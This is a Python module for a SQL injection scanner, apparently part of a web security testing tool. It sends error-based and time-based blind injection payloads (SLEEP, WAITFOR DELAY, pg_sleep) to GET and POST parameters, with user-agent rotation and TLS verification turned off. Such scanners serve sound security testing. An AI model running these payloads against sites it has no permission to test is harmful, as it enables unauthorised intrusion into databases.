"""
Pure Python SQL injection scanner — no sqlmap needed.
Injects payloads, detects errors, time delays, and content changes.
"""
import os
import re
import time
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import requests

from ._throttle import (
    BUTTON_FIELDS,
    browser_headers,
    capture_evidence,
    get_scanner_deadline,
    throttle,
    ua,
)
from .payload_tester import load_payloads

requests.packages.urllib3.disable_warnings()

SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql", "mysql_fetch", "mysql_num_rows",
    "unclosed quotation mark", "quoted string not properly terminated",
    "sqlstate", "odbc driver", "jdbc",
    "microsoft jet database", "microsoft ole db provider for sql server",
    "syntax error or access violation",
    "invalid column name", "conversion failed when converting",
    r"ora-\d{4,5}",
    "pg::syntaxerror", "pgsql error", "postgresql",
    "unterminated string literal",
    "sqlite3::query", "sqlite_error", "sqlite3.operationalerror",
    "unknown column", "table or view does not exist", "division by zero",
    "java.lang.numberformatexception", "invalid input syntax for integer",
    "invalid input syntax for type", "value too long for type",
    "invalid value for integer", "integer overflow",
    "valueerror: invalid literal for int", "typeerror: int()",
    "data truncated for column",
]

TIME_PAYLOADS = [
    "' AND SLEEP(5)-- -",
    " AND SLEEP(5)-- -",
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -",
    "' OR SLEEP(5)-- -",
    " OR SLEEP(5)-- -",
    "\" AND SLEEP(5)-- -",
    "'; WAITFOR DELAY '0:0:5'-- -",
    "; SELECT pg_sleep(5)-- -",
]


def scan(url: str, post_data: dict = None, cookies: str = None,
         headers: dict = None, output_callback=None) -> list[dict]:
    """
    Scan URL GET parameters and optional POST form fields for SQL injection.
    Returns list of confirmed injection points.
    """
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    if not params and not post_data:
        return [{"info": "No URL parameters found to test. Add ?param=value to the URL."}]

    payloads = load_payloads("sqli")
    findings = []
    hdrs = browser_headers()
    if headers:
        hdrs.update(headers)
    if not cookies:
        cookies = os.environ.get("AMISAFE_COOKIE")
    if cookies:
        hdrs["Cookie"] = cookies

    session = requests.Session()
    _deadline = time.time() + get_scanner_deadline()

    for param in params:
        if time.time() > _deadline:
            break
        if output_callback:
            output_callback(f"  Testing parameter: {param}")

        try:
            base  = session.get(url, headers=hdrs, timeout=10, verify=False)
            base2 = session.get(url, headers=hdrs, timeout=10, verify=False)
            base_len  = len(base.text)
            base_low  = base.text.lower()
            _page_stable = abs(len(base2.text) - base_len) < 50
            _baseline_sigs = {sig for sig in SQL_ERRORS if re.search(sig, base_low)}
        except Exception:
            continue

        _skip_error_based = False
        try:
            test_params = dict(params)
            test_params[param] = [params[param][0] + "'"]
            _hq = urlencode(test_params, doseq=True)
            _hresp = session.get(urlunparse(parsed._replace(query=_hq)),
                                 headers=hdrs, timeout=5, verify=False)
            _h_low = _hresp.text.lower()
            _h_new_sigs = any(re.search(s, _h_low) for s in SQL_ERRORS if s not in _baseline_sigs)
            _h_len_diff = abs(len(_hresp.text) - base_len)
            if not _h_new_sigs and _h_len_diff < 50 and _page_stable:
                _skip_error_based = True
        except Exception:
            pass

        if not _skip_error_based:
            pass
        for payload in payloads if not _skip_error_based else []:
            if time.time() > _deadline:
                break
            test_params = dict(params)
            test_params[param] = [payload]
            test_query = urlencode(test_params, doseq=True)
            test_url   = urlunparse(parsed._replace(query=test_query))

            try:
                hdrs["User-Agent"] = ua()
                resp = session.get(test_url, headers=hdrs, timeout=5, verify=False)
                throttle()
            except requests.Timeout:
                throttle()
                continue
            except Exception:
                continue

            text_low = resp.text.lower()
            for sig in SQL_ERRORS:
                if sig in _baseline_sigs:
                    continue
                if re.search(sig, text_low):
                    findings.append({
                        "type":    "error-based SQLi",
                        "param":   param,
                        "payload": payload,
                        "url":     test_url,
                        "error":   sig,
                        "severity": "CRITICAL",
                        **capture_evidence(resp),
                    })
                    break
            if findings and findings[-1].get("param") == param and findings[-1].get("payload") == payload:
                break

            throttle()

        if any(f["param"] == param for f in findings):
            continue

        _orig_val = params[param][0]
        for payload in TIME_PAYLOADS:
            if time.time() > _deadline:
                break
            test_params = dict(params)
            test_params[param] = [_orig_val + payload]
            test_query = urlencode(test_params, doseq=True)
            test_url   = urlunparse(parsed._replace(query=test_query))

            try:
                start = time.time()
                resp  = session.get(test_url, headers=hdrs, timeout=8, verify=False)
                elapsed = time.time() - start
                if elapsed >= 4.5:
                    try:
                        start2 = time.time()
                        resp2 = session.get(test_url, headers=hdrs, timeout=8, verify=False)
                        elapsed2 = time.time() - start2
                        if elapsed2 >= 4.0:
                            findings.append({
                                "type":    "time-based blind SQLi",
                                "param":   param,
                                "payload": payload,
                                "url":     test_url,
                                "delay":   f"{elapsed:.1f}s (confirmed {elapsed2:.1f}s)",
                                "severity": "CRITICAL",
                                **capture_evidence(resp2),
                            })
                            break
                    except Exception:
                        pass
            except requests.Timeout:
                findings.append({
                    "type":    "time-based blind SQLi (timeout)",
                    "param":   param,
                    "payload": payload,
                    "url":     test_url,
                    "severity": "HIGH",
                })
                break
            except Exception:
                continue

            throttle()

    if post_data:
        session2 = requests.Session()
        _post_deadline = time.time() + get_scanner_deadline()
        _post_base_secs = 0.0
        try:
            hdrs["User-Agent"] = ua()
            _t0 = time.time()
            _post_base = session2.post(url, data=post_data, headers=hdrs, timeout=10, verify=False)
            _post_base_secs = time.time() - _t0
            _post_base_low = _post_base.text.lower()
            _post_baseline_sigs = {sig for sig in SQL_ERRORS if re.search(sig, _post_base_low)}
        except Exception:
            _post_baseline_sigs = set()

        for param in [k for k in post_data if k.lower() not in BUTTON_FIELDS]:
            if output_callback:
                output_callback(f"  Testing POST param: {param}")
            for payload in payloads + list(TIME_PAYLOADS):
                if time.time() > _post_deadline:
                    break
                if any(f.get("param") == param and "[POST]" in f.get("type", "") for f in findings):
                    break
                data = {**post_data, param: payload}
                try:
                    hdrs["User-Agent"] = ua()
                    start = time.time()
                    resp  = session2.post(url, data=data, headers=hdrs, timeout=_post_base_secs + 12, verify=False)
                    elapsed = time.time() - start
                    throttle()
                except requests.Timeout:
                    if payload in TIME_PAYLOADS:
                        findings.append({
                            "type": "time-based blind SQLi (timeout) [POST]",
                            "param": param, "payload": payload, "url": url, "severity": "HIGH",
                        })
                    continue
                except Exception:
                    continue
                text_low = resp.text.lower()
                for sig in SQL_ERRORS:
                    if sig in _post_baseline_sigs:
                        continue
                    if re.search(sig, text_low):
                        findings.append({
                            "type": "error-based SQLi [POST]",
                            "param": param, "payload": payload,
                            "url": url, "error": sig, "severity": "CRITICAL",
                        })
                        break
                if findings and findings[-1].get("param") == param and findings[-1].get("payload") == payload \
                        and "error-based" in findings[-1].get("type", ""):
                    break
                if payload in TIME_PAYLOADS and elapsed >= _post_base_secs + 4.5:
                    findings.append({
                        "type": "time-based blind SQLi [POST]",
                        "param": param, "payload": payload,
                        "url": url, "delay": f"{elapsed:.1f}s", "severity": "CRITICAL",
                    })

    return findings
